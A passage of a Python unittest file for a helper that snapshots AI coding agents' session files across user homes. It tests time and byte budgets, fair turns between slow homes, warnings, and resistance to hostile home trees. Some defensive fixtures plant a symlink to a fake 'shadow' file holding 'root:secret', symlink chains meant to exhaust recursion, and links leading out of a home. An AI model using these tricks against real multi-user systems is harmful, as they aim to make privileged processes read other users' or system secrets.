            for path in [path for path in mirror if path not in listed and not left_out(path, snap)]:
                del mirror[path]
            for path, item in listed.items():
                copy, stamp = mirror.get(path, (b"", None))
                chunks = decode_chunks(item)
                if item["reset"]:
                    copy = b""
                else:
                    self.assertEqual(len(copy), chunks[0][0] if chunks else item["size"], (step, path))
                    if "since" in item:
                        back += 1
                        self.assertEqual(stamp, item["since"], (step, path))
                copy = bytearray(copy[:item["size"]].ljust(item["size"], b"\0"))
                for offset, data in chunks:
                    copy[offset:offset + len(data)] = data
                mirror[path] = bytes(copy), item["mtime"]
                with open(path, "rb") as handle:
                    real = handle.read()
                self.assertEqual(reader_tail(mirror[path][0], helper.TAIL_BYTES),
                                 reader_tail(real, helper.TAIL_BYTES), (step, path))
            self.assertTrue(set(helper.KEPT) <= set(mirror), step)
        self.assertGreater(back, 100)
        self.assertGreater(min(cuts["only"], cuts["whole"]), 20, cuts)

    def test_only_what_was_left_out_is_remembered(self):
        home, other = self.homes("a", "b")
        gone = self.put(os.path.join(home, ".grok", "sessions", "w", "s", "events.jsonl"))
        self.assertEqual(self.snapshot()[0]["omitted"], [])
        self.assertEqual(helper.KEPT, {})
        self.cut_off(home)
        self.assertEqual(len([path for path in helper.KEPT if path.startswith(home + "/")]), 4)
        self.assertFalse(set(helper.KEPT) & set(helper.SHIPPED))
        os.remove(gone)
        self.snapshot()
        # Looked for and not there, so the Mac has none of it any more.
        self.assertEqual(helper.KEPT, {})
        self.put(gone)
        self.assertTrue(self.entry(self.snapshot()[0], gone)["reset"])
        # A snapshot that never reached the Mac left nothing out.
        with mock.patch.object(helper.platform, "node", side_effect=RuntimeError("synthetic")):
            self.assertRaises(RuntimeError, self.cut_off, home)
        self.assertEqual(helper.KEPT, {})

    def test_a_home_is_remembered_for_no_more_files_than_it_may_list(self):
        # Its owner chooses their names, and can have it cut short with new
        # ones in it every time.
        home, _ = self.homes("a", "b")
        sessions = os.path.join(home, ".grok", "sessions", "w")
        with mock.patch.object(helper, "MAX_FAILED_LOOKS_PER_HOME", 5), \
                mock.patch.object(helper, "MAX_FILES_PER_HOME", 30):
            for turn in range(8):
                shutil.rmtree(sessions, True)
                for index in range(10):
                    self.put(os.path.join(sessions, "s%d-%d" % (turn, index), "summary.json"))
                    os.symlink("t%d" % index, os.path.join(sessions, "t%d" % index))
                snap, _ = self.snapshot()
                self.assertIn("could not be looked at", self.reason(snap, home))
                listed = [path for path in helper.SHIPPED if path.startswith(home)]
                kept = [path for path in helper.KEPT if path.startswith(home)]
                self.assertEqual(len([path for path in listed if path.startswith(sessions)]), 10)
                self.assertLessEqual(len(listed) + len(kept), 30)
            # The newest of them, which are the likeliest to be there still.
            self.assertEqual(set(path for path in kept if "/s6-" not in path and "/s5-" not in path), set())
            self.assertGreater(len(kept), 10)

    def only(self, snap, home):
        """What a home's one summary says was left out of it."""
        (record,) = [item for item in snap["omitted"] if item["path"] == home]
        return [path[len(home):] for path in record["only"]] if "only" in record else None

    def test_a_home_cut_short_says_which_tools_were_not_looked_through(self):
        # Named as a whole, a home that was cut anywhere had none of its
        # Codex or Grok rows answered by keys, though all their files had
        # been read.
        home, _ = self.homes("a", "b")
        self.put(os.path.join(home, ".claude-work", "projects", "p", "s.jsonl"))
        for index in range(100):
            self.put(os.path.join(home, ".claude", "projects", "p", "t%03d.jsonl" % index))
        with self.slowed("stat_or_note", [os.path.join(home, ".claude")], 0.2):
            snap, _ = self.snapshot()
            self.assertEqual(self.only(snap, home), ["/.claude", "/.claude-work"])
            # One that could not be looked at whole is not said to have been:
            # what it could not look at has no other word here.
            os.symlink("rollout-y.jsonl", os.path.join(home, ".codex", "sessions", "2026", "rollout-y.jsonl"))
            snap, _ = self.snapshot()
            self.assertEqual(self.only(snap, home), ["/.claude", "/.claude-work", "/.codex"])
        # Whichever limit it is that stops the home.
        forget_snapshots()
        os.remove(os.path.join(home, ".codex", "sessions", "2026", "rollout-y.jsonl"))
        for index in range(100):
            self.put(os.path.join(home, ".gemini", "antigravity-cli", "presence", "c%03d.lock" % index), b"")
        with mock.patch.object(helper, "MAX_RECORDS_PER_HOME", 400):
            snap, _ = self.snapshot()
        self.assertIn("record budget", self.reason(snap, home))
        self.assertEqual(self.only(snap, home), ["/.gemini/antigravity-cli"])

    def test_a_home_that_may_have_been_missed_anywhere_names_no_tools(self):
        home, _ = self.homes("a", "b")
        # Its profiles were not all looked for.
        self.assertIsNone(self.only(self.cut_off(home), home))
        # Or one could not be, and there is no room left to say which.
        os.symlink(".claude-x", os.path.join(home, ".claude-x"))
        for index in range(100):
            self.put(os.path.join(home, ".grok", "sessions", "w", "s%03d" % index, "events.jsonl"))
        with self.slowed("file_chunks", [os.path.join(home, ".grok")], 0.2), \
                mock.patch.object(helper, "cross_user", return_value=os.geteuid()):
            snap, _ = self.snapshot()
        self.assertIsNone(self.only(snap, home))
        os.remove(os.path.join(home, ".claude-x"))
        with self.slowed("file_chunks", [os.path.join(home, ".grok")], 0.2):
            snap, _ = self.snapshot()
        self.assertEqual(self.only(snap, home), ["/.grok"])
        # Nor when that would take more to say than one home may.
        for index in range(helper.MAX_LEFT_OUT_NAMED):
            self.put(os.path.join(home, ".claude-%02d" % index, "projects", "p", "s.jsonl"))
        with self.slowed("file_chunks", [home], 2):
            snap, _ = self.snapshot()
        self.assertIsNone(self.only(snap, home))

    def test_every_pattern_lies_in_its_tools_directory(self):
        # Which is what is named when the tool was not looked through.
        directories = dict(helper.TOOL_STATE_DIRS)
        for spec in helper.SPECS:
            base = helper.CLAUDE_PREFIX if spec.tool == "claude" else directories[spec.tool] + "/"
            self.assertTrue(spec.pattern.startswith(base), spec)
        self.assertEqual(set(spec.tool for spec in helper.SPECS), set(helper.TOOL_ORDER))

    def test_a_tool_with_more_than_fits_never_keeps_the_others_out(self):
        # The tools were looked through one after the other, always from the
        # first. Whatever came after the one that used the home's time up
        # was left out, and it was the same tools every time: a home with
        # years of transcripts on a slow disk never listed its Codex or its
        # Grok sessions at all.
        for name, tool, step, crowd in (
                ("a", "claude", "stat_or_note", lambda home, index: self.put(
                    os.path.join(home, ".claude", "projects", "p", "t%03d.jsonl" % index))),
                # Directories with nothing in them, so no path to look at
                # ever comes of the time they take.
                ("b", "codex", "matching", lambda home, index: os.makedirs(
                    os.path.join(home, ".codex", "sessions", "2025", "%03d" % index))),
                ("c", "grok", "matching", lambda home, index: os.makedirs(
                    os.path.join(home, ".grok", "sessions", "w", "s%03d" % index))),
                # Nor does any while it is found out which folders changed
                # last.
                ("d", "claude", None, None)):
            home, other = self.homes(name, name + "-other")
            self.put(os.path.join(home, ".gemini", "antigravity-cli", "history.jsonl"))
            for index in range(300 if crowd else 0):
                crowd(home, index)
            small = [".claude/projects/p/s.jsonl", ".codex/sessions/2026/12/23/rollout-x.jsonl",
                     ".grok/active_sessions.json", ".gemini/antigravity-cli/history.jsonl"]
            if step:
                slowed = self.slowed(step, [os.path.join(home, "." + tool)], 0.05)
            else:
                small, slowed = small[1:], self.many_folders(home, 300, 0.05)
            with slowed:
                for turn in range(3):
                    snap, took = self.snapshot()
                    self.assertIn("time", self.reason(snap, home))
                    self.assertLessEqual(took, helper.FILE_BUDGET_SECONDS + 0.1, tool)
                    listed = [item["path"] for item in snap["files"]]
                    for relative in small:
                        self.assertIn(os.path.join(home, relative), listed, (tool, turn))

    def many_folders(self, home, count, seconds):
        """So many project folders that take `seconds` each to look at."""
        projects = os.path.join(home, ".claude", "projects")
        for index in range(count):
            os.makedirs(os.path.join(projects, "q%03d" % index))
        real = helper.HomeWalk.stat

        def stat(walk, path):
            self.now[0] += seconds if os.path.dirname(path) == projects else 0
            return real(walk, path)
        return mock.patch.object(helper.HomeWalk, "stat", stat)

    def test_a_database_and_its_wal_are_read_one_after_the_other(self):
        # However long the database takes: what is written between the two
        # reads is missing from the pair.
        home, _ = self.homes("a", "b")
        for name in ("opencode.db", "opencode.db-wal"):
            self.put(os.path.join(home, ".local", "share", "opencode", name))
        read, real = [], helper.file_chunks

        def reading(spec, path, *rest):
            read.append(os.path.basename(path))
            # Well past the tool's part of the time, and well inside the
            # home's.
            self.now[0] += 1 if read[-1] == "opencode.db" else 0
            return real(spec, path, *rest)
        with mock.patch.object(helper, "file_chunks", reading):
            snap, _ = self.snapshot()
        self.assertIsNone(self.reason(snap, home))
        self.assertEqual(read[read.index("opencode.db") + 1], "opencode.db-wal")

    def test_a_home_slow_to_ship_is_whole_after_a_few_snapshots(self):
        # Each file once: what one snapshot listed the next lists again. A
        # file that goes unlisted is forgotten and ships whole again later,
        # so a home whose snapshots each left out what the last one had
        # reached would ship the same files over and over.
        home, _ = self.homes("a", "b")
        for index in range(20):
            for relative in (".claude/projects/p/t%02d.jsonl", ".grok/sessions/w/s%02d/events.jsonl",
                             ".codex/sessions/2026/12/22/rollout-%02d.jsonl"):
                self.put(os.path.join(home, relative % index))
        ships, snapshots = collections.Counter(), 0
        with self.slowed("tail_window", [home], 0.2):
            while snapshots == 0 or self.reason(snap, home):
                snap, _ = self.snapshot()
                snapshots += 1
                self.assertLess(snapshots, 10)
                ships.update(item["path"] for item in snap["files"]
                             if item["chunks"] and item["path"].startswith(home + "/"))
        # 63 files at a fifth of a second each, half of the ten seconds the
        # first time and then all of them.
        self.assertLessEqual(snapshots, 2)
        self.assertEqual(len(ships), 63)
        self.assertEqual(set(ships.values()), {1})

    def test_every_kind_of_look_draws_on_the_share(self):
        slow, other = self.homes("a", "b")
        for index in range(300):
            os.makedirs(os.path.join(slow, ".codex", "sessions", "2025", "%03d" % index))
            os.makedirs(os.path.join(slow, ".claude-%03d" % index, "projects"))
        whole = None
        for name, owner, beneath in (
                (None, None, ""), ("lstat", os, ""), ("scandir", os, ""), ("isdir", os.path, ""),
                ("stat", os, ""), ("matching", helper, ""), ("matching", helper, "/.codex"),
                ("claude_root", helper, ""), ("mirrorable", helper, "")):
            forget_snapshots()
            with self.slowed(name, [slow + beneath], 0.25, owner) if name \
                    else contextlib.nullcontext():
                snap, took = self.snapshot()
            whole = whole or self.listed(snap, other)
            self.assertLess(took, self.MAC_SECONDS / 2, (name, beneath))
            self.assertEqual(self.listed(snap, other), whole, (name, beneath))

    def test_a_listing_that_never_seems_to_end_is_cut_at_the_share(self):
        slow, other = self.homes("a", "b")
        real, read = os.scandir, []
        directory = os.path.join(slow, ".codex", "sessions")

        def scandir(path="."):
            iterator = real(path)
            if path != directory:
                return iterator

            class Slow(object):
                def __enter__(self):
                    return self

                def __exit__(self, *info):
                    iterator.close()

                def __iter__(inner):
                    entry = next(iterator)
                    while True:
                        self.now[0] += 0.001
                        read.append(entry.name)
                        yield entry
            return Slow()
        with mock.patch.object(helper.os, "scandir", scandir):
            snap, took = self.snapshot()
        self.assertLess(len(read), helper.MAX_WALK_ENTRIES / 2)
        self.assertLessEqual(took, helper.FILE_BUDGET_SECONDS + 2)
        self.assertIn("time", self.reason(snap, slow))
        self.assertIn("/.grok/active_sessions.json", self.listed(snap, other))
        self.assertEqual(len(snap["warnings"]), 1)
        self.assertIn("out of time", snap["warnings"][0])
        # Cut by the time for all of the homes, it is no doing of its own.
        forget_snapshots()
        with mock.patch.object(helper.os, "scandir", scandir), \
                mock.patch.object(helper, "FILE_BUDGET_SECONDS", 1):
            snap, _ = self.snapshot()
        self.assertIn("time", self.reason(snap, slow))
        self.assertEqual(len(snap["warnings"]), 1)
        self.assertIn("take turns", snap["warnings"][0])

    def turns(self, homes, slow, snapshots, name, seconds):
        """For each home, which of so many snapshots listed any of it, with
        `name` taking `seconds` for a look at any of the `slow` ones."""
        listed = dict((home, []) for home in homes)
        with self.slowed(name, slow, seconds):
            for turn in range(snapshots):
                snap, took = self.snapshot()
                self.assertLessEqual(took, helper.FILE_BUDGET_SECONDS + seconds)
                for home in homes:
                    if [path for path in self.listed(snap, home) if path]:
                        listed[home].append(turn)
                    else:
                        # Not reached is not the same as nothing there.
                        self.assertIn("time", self.reason(snap, home))
        return listed

    def test_homes_that_use_up_the_time_never_keep_another_from_its_turn(self):
        # The total is what keeps a snapshot inside the Mac's timeout, so
        # homes enough can use it up. Taken in the same order each time,
        # whichever came after them would never be looked at again.
        homes = self.homes(*["s%02d" % index for index in range(12)] + ["z"])
        slow, last = homes[:-1], homes[-1]
        for home in slow:
            for index in range(20):
                self.put(os.path.join(home, ".grok", "sessions", "w", "s%02d" % index, "events.jsonl"))
        # The time goes the same way whichever step of a look is the slow one.
        for name, seconds in (("file_chunks", 1), ("claude_root", 0.6)):
            forget_snapshots()
            listed = self.turns(homes, slow, 24, name, seconds)
            self.assertNotIn(0, listed[last])
            # The one home that takes next to nothing misses a turn at most
            # now and then, and those that take all they can have theirs.
            self.assertGreaterEqual(len(listed[last]), 18, name)
            self.assertTrue(all(later - turn <= 3 for turn, later in
                                zip(listed[last], listed[last][1:])), name)
            for home in slow:
                self.assertGreaterEqual(len(listed[home]), 3, (name, listed))

    def test_homes_that_are_only_slow_all_have_their_turn(self):
        # None takes much of its share, and there are more than fit.
        homes = self.homes(*["h%02d" % index for index in range(30)])
        for name, seconds in (("file_chunks", 0.3), ("claude_root", 0.25)):
            forget_snapshots()
            listed = self.turns(homes, homes, 9, name, seconds)
            for home in homes:
                self.assertGreaterEqual(len(listed[home]), 2, (name, listed))

    def test_homes_that_are_slow_to_list_take_turns_within_the_total(self):
        # Every home's top level is listed to find its Claude roots, and
        # once the time for that was over each home left was listed all the
        # same. With homes enough that used up the files' time as well, so
        # none of them was looked at any further, on any snapshot.
        homes = self.homes(*["h%02d" % index for index in range(60)])
        with self.slowed("top_level", homes, 0.25):
            _, took = self.snapshot()
        self.assertLessEqual(took, helper.ROOT_BUDGET_SECONDS + 0.25)
        forget_snapshots()
        listed = self.turns(homes, homes, 7, "top_level", 0.25)
        for home in homes:
            self.assertTrue(listed[home], listed)

    def test_a_byte_total_used_up_moves_whoever_missed_it_forward(self):
        homes = self.homes("a", "b", "c", "z")
        sessions = ".grok/sessions/w/s%d/summary.json"
        with mock.patch.object(helper, "HOME_BYTES_BUDGET", 3000), \
                mock.patch.object(helper, "SNAPSHOT_BYTES_BUDGET", 6000):
            missed = 0
            for turn in range(8):
                for home in homes[:-1]:
                    # Rewritten every time, so never unchanged.
                    for index in range(4):
                        path = self.put(os.path.join(home, sessions % index), b"{" + b" " * 900 + b"}")
                        os.utime(path, (time.time() - 60, time.time() - 60 + turn))
                path = self.put(os.path.join(homes[-1], sessions % 0), b"{}")
                os.utime(path, (time.time() - 60, time.time() - 60 + turn))
                snap, _ = self.snapshot()
                missed += path not in [item["path"] for item in snap["files"]]
        self.assertLessEqual(missed, 1)

    def test_a_slow_process_table_leaves_the_files_less_time(self):
        # Each half has limits of its own, and it is the two together that
        # the Mac waits for.
        home, = self.homes("a")
        for index in range(60):
            self.put(os.path.join(home, ".grok", "sessions", "w", "s%02d" % index, "events.jsonl"))

        def table(warnings, over=None, owners=None):
            self.now[0] += 18
            return []
        with self.slowed("file_chunks", [home], 0.5), \
                mock.patch.object(helper, "agent_processes", side_effect=table):
            snap, took = self.snapshot()
        self.assertLessEqual(took, helper.SNAPSHOT_SECONDS + 1)
        self.assertLess(took, self.MAC_SECONDS - 5)
        self.assertIn("time", self.reason(snap, home))
        self.assertTrue(snap["files"])
        # With none left over, not even a home's names are looked at.
        with mock.patch.object(helper, "SNAPSHOT_SECONDS", 18), \
                mock.patch.object(helper, "agent_processes", side_effect=table), \
                self.slowed("top_level", [home], 1):
            snap, took = self.snapshot()
        self.assertEqual(took, 18)
        self.assertIn("time", self.reason(snap, home))

    def test_a_home_alone_may_use_the_whole_time(self):
        # A share protects the other homes. With none to protect, a home
        # that is honestly large and slow gets all there is, whether it is
        # its files or its Claude profiles that take the time.
        home, = self.homes("a")
        for index in range(60):
            self.put(os.path.join(home, ".grok", "sessions", "w", "s%02d" % index, "events.jsonl"))
        for index in range(7):
            self.put(os.path.join(home, ".claude-%d" % index, "projects", "p", "s.jsonl"))
        for name, seconds in (("file_chunks", 0.125), ("claude_root", 1)):
            forget_snapshots()
            with self.slowed(name, [home], seconds):
                snap, took = self.snapshot()
            self.assertGreater(took, helper.FILE_SECONDS_PER_HOME * 2)
            self.assertLessEqual(took, helper.FILE_BUDGET_SECONDS, name)
            self.assertIsNone(self.reason(snap, home), name)
            listed = self.listed(snap, home)
            self.assertEqual(len([path for path in listed if "events" in path]), 60, name)
            self.assertEqual(len([path for path in listed if path.endswith("/p/s.jsonl")]), 8, name)
        # All there is, for both together, and past that it is the home that
        # is named: there is no other to take turns with.
        for seconds, each in ((4, 0), (0.25, 0.5)):
            forget_snapshots()
            with self.slowed("claude_root", [home], seconds), self.slowed("file_chunks", [home], each):
                snap, took = self.snapshot()
            self.assertLessEqual(took, helper.FILE_BUDGET_SECONDS + max(seconds, each))
            self.assertIn("time", self.reason(snap, home))
            self.assertEqual(len(snap["warnings"]), 1)
            self.assertIn(home + " ", snap["warnings"][0])

    def test_a_home_cut_short_is_named_in_a_warning(self):
        # The Mac keeps what it has wherever the helper could not look, and
        # says nothing of it: rows went stale, or never came, without a
        # word anywhere. The warnings are what it logs.
        slow, other = self.homes("a", "b")
        for index in range(20):
            self.put(os.path.join(slow, ".grok", "sessions", "w", "s%02d" % index, "events.jsonl"))
        for profile in (".claude-work", ".claude-rest"):
            self.put(os.path.join(slow, profile, "projects", "p", "s.jsonl"))
        self.assertEqual(self.snapshot()[0]["warnings"], [])
        for cut in (self.slowed("file_chunks", [slow], 0.5), self.slowed("claude_root", [slow], 1.3),
                    mock.patch.object(helper, "MAX_RECORDS_PER_HOME", 30),
                    mock.patch.object(helper, "MAX_TEXT_BYTES_PER_HOME", 9000)):
            forget_snapshots()
            with cut:
                # Alike every time, since the Mac logs whatever is new.
                said = [self.snapshot()[0] for _ in range(3)]
            reason = self.reason(said[0], slow)
            self.assertTrue(reason)
            for snap in said:
                self.assertEqual(len(snap["warnings"]), 1, snap["warnings"])
                self.assertIn(slow + " ", snap["warnings"][0])
                self.assertIn(reason, snap["warnings"][0])
        # What is past these is omitted by its own path, every time.
        for limit, count, words in (("MAX_WALK_ENTRIES", 40, "walk budget"),
                                    ("MAX_FILES_PER_HOME", 8, "file budget")):
            forget_snapshots()
            with mock.patch.object(helper, limit, count):
                said = [self.snapshot()[0] for _ in range(3)]
            for snap in said:
                self.assertIsNone(self.reason(snap, slow))
                self.assertTrue([item for item in snap["omitted"] if words in item["reason"]])
                self.assertEqual(len(snap["warnings"]), 1, snap["warnings"])
                self.assertIn(slow + " ", snap["warnings"][0])
                self.assertIn(words, snap["warnings"][0])
        # What only ships later is no news.
        forget_snapshots()
        with mock.patch.object(helper, "HOME_BYTES_BUDGET", 50):
            snap, _ = self.snapshot()
        self.assertTrue([item for item in snap["omitted"] if "ships later" in item["reason"]])
        self.assertEqual(snap["warnings"], [])

    def test_homes_a_total_leaves_out_are_said_once_to_take_turns(self):
        # Others miss out every time, so naming them would be news to log
        # on every poll of a host with many slow homes.
        homes = self.homes(*["h%02d" % index for index in range(30)])
        with self.slowed("claude_root", homes, 0.25):
            snaps = [self.snapshot()[0] for _ in range(4)]
        missed = [set(home for home in homes if self.reason(snap, home)) for snap in snaps]
        self.assertGreater(len(set.union(*missed)), len(missed[0]))
        for snap in snaps:
            self.assertEqual(snap["warnings"], snaps[0]["warnings"])
            self.assertEqual(len(snap["warnings"]), 1)
            self.assertIn("take turns", snap["warnings"][0])

    def test_a_home_of_unresolvable_names_costs_a_fixed_number_of_looks(self):
        # As many names as a walk will list, each as dear to resolve as a
        # full chain of links. Only once the loop was over were they
        # counted, so all of them were tried, on every poll.
        hostile, other = self.homes("a", "b")
        whole = self.listed(self.snapshot()[0], other)
        presence = os.path.join(hostile, ".gemini", "antigravity-cli", "presence")
        os.makedirs(presence)
        names = ["c%06d.lock" % index for index in range(helper.MAX_WALK_ENTRIES)]
        real_names, real_stat, tried = helper.HomeWalk.read_names, os.stat, []

        def read_names(walk, directory, directories, limit):
            found = real_names(walk, directory, directories, limit)
            return found if directory != presence and found[0] != ["planted"] else (names, len(names), False)

        def stat(path, *args, **kwargs):
            if str(path).endswith(".lock"):
                tried.append(path)
                self.now[0] += 0.002
                raise OSError(errno.ELOOP, os.strerror(errno.ELOOP))
            return real_stat(path, *args, **kwargs)
        self.put(os.path.join(presence, "planted"))
        for foreign in (None, os.geteuid()):
            del tried[:]
            helper.SHIPPED.clear()
            with mock.patch.object(helper, "cross_user", return_value=foreign), \
                    mock.patch.object(helper.HomeWalk, "read_names", read_names), \
                    mock.patch.object(helper.os, "stat", stat):
                snap, took = self.snapshot()
            # The listing cut short is a failed look of its own.
            self.assertEqual(len(tried), helper.MAX_FAILED_LOOKS_PER_HOME - 1)
            self.assertLess(took, self.MAC_SECONDS / 2)
            self.assertIn("could not be looked at", self.reason(snap, hostile))
            self.assertEqual(self.listed(snap, other), whole)

    def test_a_few_unreadable_paths_still_name_themselves(self):
        home, = self.homes("a")
        locks = [os.path.join(home, ".gemini", "antigravity-cli", "presence", "c%03d.lock" % index)
                 for index in range(200)]
        os.makedirs(os.path.dirname(locks[0]))
        for lock in locks:
            os.symlink(os.path.basename(lock), lock)
        snap, _ = self.snapshot()
        self.assertIsNone(self.reason(snap, home))
        self.assertEqual([item["path"] for item in snap["omitted"]], locks)


class CrossUserReadTests(unittest.TestCase):
    """Root reading another user's home: that user chooses every name in
    it, so a link must not steer root's reads, or hide another user's
    sessions, and a FIFO must not stall the snapshot. These run as an
    ordinary user, so "another user's" is cross_user saying so, with the
    owner being this process's own uid."""

    def setUp(self):
        stop_the_clock(self)
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-cross-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.a = os.path.join(self.base, "a")
        self.b = os.path.join(self.base, "b")
        self.outside = os.path.join(self.base, "outside")
        for directory in (self.a, self.b, self.outside):
            os.mkdir(directory)
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.a + ":" + self.b})
        env.start()
        self.addCleanup(env.stop)
        ps = mock.patch.object(helper, "agent_processes", return_value=[])
        ps.start()
        self.addCleanup(ps.stop)
        forget_snapshots()
        self.addCleanup(forget_snapshots)
        self.owner = os.geteuid()

    def foreign(self, owner=None):
        owner = self.owner if owner is None else owner
        return mock.patch.object(helper, "cross_user", return_value=owner)

    def put(self, path, data=b'{"x":1}\n'):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as handle:
            handle.write(data)
        return path

    def paths(self, snap):
        return [item["path"] for item in snap["files"]]

    def test_link_out_of_the_home_is_omitted_not_shipped(self):
        secret = self.put(os.path.join(self.outside, "shadow"), b"root:secret\n")
        os.makedirs(os.path.join(self.a, ".grok"))
        link = os.path.join(self.a, ".grok", "active_sessions.json")
        os.symlink(secret, link)
        with self.foreign():
            snap = helper.snapshot()
        self.assertNotIn(link, self.paths(snap))
        self.assertIn({"path": link, "reason": "leads outside its home"}, snap["omitted"])
        self.assertNotIn(base64.b64encode(b"root:secret\n").decode("ascii"), json.dumps(snap))

    def chain(self, head, length=1500):
        """Makes `head` the first of `length` links, each to the next, the
        last to a directory. Before Python 3.13 os.path.realpath follows
        each link in a frame of its own, with no limit of the kernel's, so
        resolving through it raises RecursionError."""
        home = os.path.dirname(head)
        while os.path.dirname(home) != self.base:
            home = os.path.dirname(home)
        links = tempfile.mkdtemp(prefix=".chain-", dir=home)
        os.mkdir(os.path.join(links, "l%d" % length))
        for n in range(length):
            os.symlink("l%d" % (n + 1), os.path.join(links, "l%d" % n))
        os.makedirs(os.path.dirname(head), exist_ok=True)
        os.symlink(os.path.join(links, "l0"), head)

    def test_a_link_chain_costs_only_its_own_paths(self):
        # find_01ES21Y9YSjydbG9EEvfFsNf: the chain's RecursionError passed
        # every handler expecting OSError and failed the whole snapshot,
        # every user's files and processes with it.
        agy = os.path.join(self.a, ".gemini", "antigravity-cli")
        self.put(os.path.join(agy, "conversations", "c1.db"), b"db")
        self.chain(os.path.join(agy, "presence"))
        self.chain(os.path.join(self.a, ".grok"))
        self.chain(os.path.join(self.a, ".claude-x", "projects"))
        theirs = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with self.foreign():
            snap = helper.snapshot()
        self.assertTrue(snap["ok"])
        self.assertIn(theirs, self.paths(snap))
        self.assertNotIn(os.path.join(agy, "conversations", "c1.db"), self.paths(snap))
        omitted = dict((item["path"], item["reason"]) for item in snap["omitted"])
        self.assertIn("cannot", omitted.get(os.path.join(self.a, ".grok", "active_sessions.json"), ""))
        # The same chain reached between a check and the resolve. Python
        # 3.13 and later resolve links in a loop and follow the chain to its
        # end, so the RecursionError older ones raise is raised here on
        # every version.
        real_isdir = os.path.isdir
        with self.foreign(), mock.patch.object(helper.os.path, "isdir",
                                               lambda p: True if p.endswith("projects")
                                               else real_isdir(p)), \
                mock.patch.object(helper.os.path, "realpath",
                                  too_deep_under(os.path.join(self.a, ".claude-x"))):
            self.assertNotIn(os.path.join(self.a, ".claude-x", "projects"),
                             helper.claude_roots([]))

    def test_a_link_chain_at_a_hook_marker_costs_only_its_home(self):
        for marker in helper.HOOK_MARKERS:
            self.chain(os.path.join(self.a, marker))
        self.put(os.path.join(self.b, helper.HOOK_MARKERS[0]), b"#!/bin/sh\n")
        with self.foreign():
            self.assertEqual(helper.hook_homes(), [self.b])
        # Whatever else one home's tree raises stays with that home.
        real = helper.has_bridge_marker

        def marker(home):
            if home == self.a:
                raise RuntimeError("hostile tree")
            return real(home)
        with self.foreign(), mock.patch.object(helper, "has_bridge_marker", marker):
            self.assertEqual(helper.hook_homes(), [self.b])

    def agy(self, home, name):
        return os.path.join(home, ".gemini", "antigravity-cli", name)

    def test_names_that_lead_into_a_long_chain_cost_the_limit_each(self):
        # Each of these cost the whole chain again on every snapshot: a
        # thousand links before Python 3.13 gave up, all of them after.
        presence = self.agy(self.a, "presence")
        self.chain(os.path.join(self.a, "head"))
        os.makedirs(presence)
        for index in range(50):
            os.symlink(os.path.join(self.a, "head"), os.path.join(presence, "c%02d.lock" % index))
        theirs = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with self.foreign(), Touched() as touched:
            snap = helper.snapshot()
        self.assertLessEqual(touched.calls["readlink"], 50 * (helper.LINK_HOPS_MAX + 1))
        self.assertLessEqual(sum(touched.calls.values()), 50 * 3 * helper.LINK_HOPS_MAX)
        reasons = dict((item["path"], item["reason"]) for item in snap["omitted"])
        for index in range(50):
            self.assertIn("symbolic links", reasons[os.path.join(presence, "c%02d.lock" % index)])
        self.assertIn(theirs, self.paths(snap))

    def test_a_directory_is_resolved_once_however_many_names_it_holds(self):
        presence = self.agy(self.a, "presence")
        self.chain(presence, length=30)
        locks = [self.put(os.path.join(presence, "c%03d.lock" % index), b"") for index in range(200)]
        with self.foreign(), Touched() as touched:
            snap = helper.snapshot()
        self.assertEqual([path for path in self.paths(snap) if path in locks], locks)
        self.assertLessEqual(touched.calls["readlink"], 35)

    def test_every_spelling_of_a_link_within_a_home_resolves(self):
        # The home itself is reached through a link, as /home may be one.
        data = os.path.join(self.base, "data")
        os.mkdir(data)
        os.symlink("data", os.path.join(self.base, "homes"))
        home, real = os.path.join(self.base, "homes", "u"), os.path.join(data, "u")
        self.put(os.path.join(real, "dotfiles", "grok", "active_sessions.json"), b"{}")
        os.symlink("dotfiles", os.path.join(real, "alias"))
        self.put(os.path.join(real, ".claude", "projects", "p", "s.jsonl"))
        os.symlink(".claude", os.path.join(real, ".claude-work"))
        link = os.path.join(real, ".grok")
        with self.foreign(), mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": home}):
            for text in ("dotfiles/grok", "./dotfiles//grok/", "alias/grok",
                         home + "/dotfiles/grok", real + "/dotfiles/grok",
                         home + "//./alias/grok", "../u/dotfiles/grok",
                         "../../data/u/alias/grok", "dotfiles/../alias/grok"):
                os.symlink(text, link)
                helper.SHIPPED.clear()
                snap = helper.snapshot()
                self.assertIn(os.path.join(home, ".grok", "active_sessions.json"),
                              self.paths(snap), text)
                # One profile linked to another is that profile, once.
                self.assertEqual([path for path in self.paths(snap) if path.endswith("s.jsonl")],
                                 [os.path.join(home, ".claude", "projects", "p", "s.jsonl")])
                self.assertEqual(snap["omitted"], [], text)
                os.remove(link)

    def test_nothing_a_link_out_of_a_home_names_is_touched(self):
        # Even a stat mounts what an automounter keeps at that path, or
        # waits on a mount that has stalled, and every user waits with it.
        self.put(os.path.join(self.outside, "projects", "p", "s.jsonl"))
        self.put(os.path.join(self.outside, "sessions", "w", "s", "summary.json"), b"{}")
        self.put(os.path.join(self.outside, "active_sessions.json"), b"{}")
        self.put(os.path.join(self.a, "in", "f"))
        links = {
            ".grok": self.outside,
            ".codex/sessions": "../../outside/sessions",
            ".claude-x": self.outside,
            ".claude-y/projects": os.path.join(self.outside, "projects"),
            ".kimi-code/session_index.jsonl": os.path.join(self.outside, "active_sessions.json"),
            ".bearcode": self.a + "/../outside",
            ".gemini/antigravity-cli/presence": "/net/nowhere/presence",
            ".gemini/antigravity-cli/conversations": self.a + "/hop",
            "hop": self.b + "/x",
        }
        for relative, text in links.items():
            path = os.path.join(self.a, relative)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            os.symlink(text, path)
        theirs = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with self.foreign(), Touched() as touched:
            snap = helper.snapshot()
        self.assertEqual(touched.under(self.outside), [])
        self.assertEqual(touched.under("/net"), [])
        self.assertEqual(touched.under(os.path.join(self.b, "x")), [])
        self.assertEqual(self.paths(snap), [theirs])
        reasons = dict((item["path"], item["reason"]) for item in snap["omitted"])
        for path in (".grok/active_sessions.json", ".codex/sessions", ".bearcode/session_index.jsonl",
